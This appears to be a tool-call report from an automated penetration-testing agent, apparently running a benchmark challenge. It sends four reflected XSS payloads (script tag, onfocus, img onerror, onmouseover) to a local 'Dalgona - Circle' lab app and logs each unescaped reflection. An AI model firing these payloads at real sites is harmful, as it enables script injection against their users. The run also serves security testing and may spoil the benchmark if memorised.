# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Mrpvw9V9hAPa4t8eUy0fmOhret
- **Identifier**: xss_quote_escape_variants

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form:
    solution: '{{params(payload)}}'
fuzztag: true
https: auto
keyword: alert
max-body-size: 8192
max-requests: 100
method: POST
query: {}
redirect-times: 3
runtime_id: fc6d552f-e3d6-46b2-a48b-a1e5dd357961
timeout: 10
url: http://127.0.0.1:32972/page
variables:
    payload:
        - '"><script>alert(''XSS'')</script>'
        - '" autofocus onfocus="alert(''XSS'')'
        - '"><img src=x onerror="alert(''XSS'')">'
        - '" onmouseover="alert(''XSS'')" x="'
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 942,
      "duration_ms": 212,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "alert",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  19 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  20 |                     \n  21 |                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n  22 \u003e                     \u003cinput type=text name=solution placeholder=\"Enter solution...\" value=\"\"\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e\"\u003e\n                                                                                                            ^~~~~~                \n  23 |                 \u003c/form\u003e\n  24 |             \u003c/div\u003e\n  25 |         \u003c/div\u003e\n"
      ],
      "path": "/page",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /page HTTP/1.1\r\nHost: 127.0.0.1:32972\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 62\r\n\r\nsolution=%22%3E%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 306,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:52:54 GMT\r\nContent-Length: 942\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss9.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\" method=\"post\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=solution placeholder=\"Enter solution...\" value=\"\"\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-445635773.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:52:54 GMT\r\nContent-Length: 942\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss9.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\" method=\"post\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=solution placeholder=\"Enter solution...\" value=\"\"\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1097,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32972/page"
    },
    {
      "artifact_error": null,
      "body_size": 944,
      "duration_ms": 202,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "alert",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  19 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  20 |                     \n  21 |                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n  22 \u003e                     \u003cinput type=text name=solution placeholder=\"Enter solution...\" value=\"\" autofocus onfocus=\"alert('XSS')\"\u003e\n                                                                                                                       ^~~~~~       \n  23 |                 \u003c/form\u003e\n  24 |             \u003c/div\u003e\n  25 |         \u003c/div\u003e\n"
      ],
      "path": "/page",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /page HTTP/1.1\r\nHost: 127.0.0.1:32972\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 56\r\n\r\nsolution=%22+autofocus+onfocus%3D%22alert%28%27XSS%27%29",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 300,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:52:54 GMT\r\nContent-Length: 944\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss9.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\" method=\"post\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=solution placeholder=\"Enter solution...\" value=\"\" autofocus onfocus=\"alert('XSS')\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-3760779647.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:52:54 GMT\r\nContent-Length: 944\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss9.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\" method=\"post\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=solution placeholder=\"Enter solution...\" value=\"\" autofocus onfocus=\"alert('XSS')\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1099,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32972/page"
    },
    {
      "artifact_error": null,
      "body_size": 947,
      "duration_ms": 190,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "alert",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  19 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  20 |                     \n  21 |                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n  22 \u003e                     \u003cinput type=text name=solution placeholder=\"Enter solution...\" value=\"\"\u003e\u003cimg src=x onerror=\"alert('XSS')\"\u003e\"\u003e\n                                                                                                                        ^~~~~~         \n  23 |                 \u003c/form\u003e\n  24 |             \u003c/div\u003e\n  25 |         \u003c/div\u003e\n"
      ],
      "path": "/page",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /page HTTP/1.1\r\nHost: 127.0.0.1:32972\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 69\r\n\r\nsolution=%22%3E%3Cimg+src%3Dx+onerror%3D%22alert%28%27XSS%27%29%22%3E",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 313,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:52:55 GMT\r\nContent-Length: 947\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss9.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\" method=\"post\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=solution placeholder=\"Enter solution...\" value=\"\"\u003e\u003cimg src=x onerror=\"alert('XSS')\"\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-2171102038.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:52:55 GMT\r\nContent-Length: 947\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss9.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\" method=\"post\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=solution placeholder=\"Enter solution...\" value=\"\"\u003e\u003cimg src=x onerror=\"alert('XSS')\"\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1102,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32972/page"
    },
    {
      "artifact_error": null,
      "body_size": 943,
      "duration_ms": 192,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "alert",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  19 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  20 |                     \n  21 |                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n  22 \u003e                     \u003cinput type=text name=solution placeholder=\"Enter solution...\" value=\"\" onmouseover=\"alert('XSS')\" x=\"\"\u003e\n                                                                                                                 ^~~~~~            \n  23 |                 \u003c/form\u003e\n  24 |             \u003c/div\u003e\n  25 |         \u003c/div\u003e\n"
      ],
      "path": "/page",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /page HTTP/1.1\r\nHost: 127.0.0.1:32972\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 61\r\n\r\nsolution=%22+onmouseover%3D%22alert%28%27XSS%27%29%22+x%3D%22",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 305,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:52:55 GMT\r\nContent-Length: 943\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss9.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\" method=\"post\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=solution placeholder=\"Enter solution...\" value=\"\" onmouseover=\"alert('XSS')\" x=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-4162955311.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:52:55 GMT\r\nContent-Length: 943\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss9.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\" method=\"post\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=solution placeholder=\"Enter solution...\" value=\"\" onmouseover=\"alert('XSS')\" x=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1098,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32972/page"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-results-694956596.txt",
  "request_completed_count": 4,
  "request_count": 4,
  "request_sent_count": 4,
  "response_received_count": 4,
  "status_code_distribution": {
    "200": 4
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 4 requests, concurrent=1 ===
[info] [1/4] http://127.0.0.1:32972/page -> status=200, body=942 bytes, duration=212ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/4] http://127.0.0.1:32972/page -> status=200, body=944 bytes, duration=202ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/4] http://127.0.0.1:32972/page -> status=200, body=947 bytes, duration=190ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/4] http://127.0.0.1:32972/page -> status=200, body=943 bytes, duration=192ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-results-694956596.txt
[info] === Batch Request Summary ===
Total: 4, Sent: 4, Responses: 4, Filtered: 0, Transport errors: 0
Status distribution: map[200:4]

--- Request #1 ---
URL: http://127.0.0.1:32972/page
Path: /page
HTTPS: false
Status: 200
Size: 942 bytes
Duration: 212ms
request #1 packet (preview):
POST /page HTTP/1.1
Host: 127.0.0.1:32972
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 62

solution=%22%3E%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-445635773.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 09:52:54 GMT
Content-Length: 942


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss9.css">
            <title>Dalgona - Circle</title>
        </head>
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form" method="post">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=solution placeholder="Enter solution..." value=""><script>alert('XSS')</script>">
                </form>
            </div>
        </div>
    </html>

Keyword Match [alert]:
  19 |                     <img class="text-img" src="static/img/logo5_white.png">
  20 |                     
  21 |                     <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  22 >                     <input type=text name=solution placeholder="Enter solution..." value=""><script>alert('XSS')</script>">
                                                                                                            ^~~~~~                
  23 |                 </form>
  24 |             </div>
  25 |         </div>


--- Request #2 ---
URL: http://127.0.0.1:32972/page
Path: /page
HTTPS: false
Status: 200
Size: 944 bytes
Duration: 202ms
request #2 packet (preview):
POST /page HTTP/1.1
Host: 127.0.0.1:32972
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 56

solution=%22+autofocus+onfocus%3D%22alert%28%27XSS%27%29
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-3760779647.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 09:52:54 GMT
Content-Length: 944


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss9.css">
            <title>Dalgona - Circle</title>
        </head>
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form" method="post">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=solution placeholder="Enter solution..." value="" autofocus onfocus="alert('XSS')">
                </form>
            </div>
        </div>
    </html>

Keyword Match [alert]:
  19 |                     <img class="text-img" src="static/img/logo5_white.png">
  20 |                     
  21 |                     <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  22 >                     <input type=text name=solution placeholder="Enter solution..." value="" autofocus onfocus="alert('XSS')">
                                                                                                                       ^~~~~~       
  23 |                 </form>
  24 |             </div>
  25 |         </div>


--- Request #3 ---
URL: http://127.0.0.1:32972/page
Path: /page
HTTPS: false
Status: 200
Size: 947 bytes
Duration: 190ms
request #3 packet (preview):
POST /page HTTP/1.1
Host: 127.0.0.1:32972
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 69

solution=%22%3E%3Cimg+src%3Dx+onerror%3D%22alert%28%27XSS%27%29%22%3E
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-2171102038.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 09:52:55 GMT
Content-Length: 947


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss9.css">
            <title>Dalgona - Circle</title>
        </head>
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form" method="post">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=solution placeholder="Enter solution..." value=""><img src=x onerror="alert('XSS')">">
                </form>
            </div>
        </div>
    </html>

Keyword Match [alert]:
  19 |                     <img class="text-img" src="static/img/logo5_white.png">
  20 |                     
  21 |                     <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  22 >                     <input type=text name=solution placeholder="Enter solution..." value=""><img src=x onerror="alert('XSS')">">
                                                                                                                        ^~~~~~         
  23 |                 </form>
  24 |             </div>
  25 |         </div>


--- Request #4 ---
URL: http://127.0.0.1:32972/page
Path: /page
HTTPS: false
Status: 200
Size: 943 bytes
Duration: 192ms
request #4 packet (preview):
POST /page HTTP/1.1
Host: 127.0.0.1:32972
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 61

solution=%22+onmouseover%3D%22alert%28%27XSS%27%29%22+x%3D%22
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-4162955311.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 09:52:55 GMT
Content-Length: 943


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss9.css">
            <title>Dalgona - Circle</title>
        </head>
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form" method="post">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=solution placeholder="Enter solution..." value="" onmouseover="alert('XSS')" x="">
                </form>
            </div>
        </div>
    </html>

Keyword Match [alert]:
  19 |                     <img class="text-img" src="static/img/logo5_white.png">
  20 |                     
  21 |                     <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  22 >                     <input type=text name=solution placeholder="Enter solution..." value="" onmouseover="alert('XSS')" x="">
                                                                                                                 ^~~~~~            
  23 |                 </form>
  24 |             </div>
  25 |         </div>


=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /page | 200 | 942 | 212ms | 
2 | /page | 200 | 944 | 202ms | 
3 | /page | 200 | 947 | 190ms | 
4 | /page | 200 | 943 | 192ms | 

[info] multi-packet summary: requests=4, sent=4, responses=4, filtered=0, errors=0, status=map[200:4]


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/23_session_20261201_fc6d5/task_react-http12700132972the_main_goal_i-3Mrpsv7W/tool_calls/4_do_http_request_xss_quote_escape_variants/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/23_session_20261201_fc6d5/task_react-http12700132972the_main_goal_i-3Mrpsv7W/tool_calls/4_do_http_request_xss_quote_escape_variants/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/23_session_20261201_fc6d5/task_react-http12700132972the_main_goal_i-3Mrpsv7W/tool_calls/4_do_http_request_xss_quote_escape_variants/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/23_session_20261201_fc6d5/task_react-http12700132972the_main_goal_i-3Mrpsv7W/tool_calls/4_do_http_request_xss_quote_escape_variants/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/23_session_20261201_fc6d5/task_react-http12700132972the_main_goal_i-3Mrpsv7W/tool_calls/4_do_http_request_xss_quote_escape_variants/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/23_session_20261201_fc6d5/task_react-http12700132972the_main_goal_i-3Mrpsv7W/tool_calls/4_do_http_request_xss_quote_escape_variants/result.json)
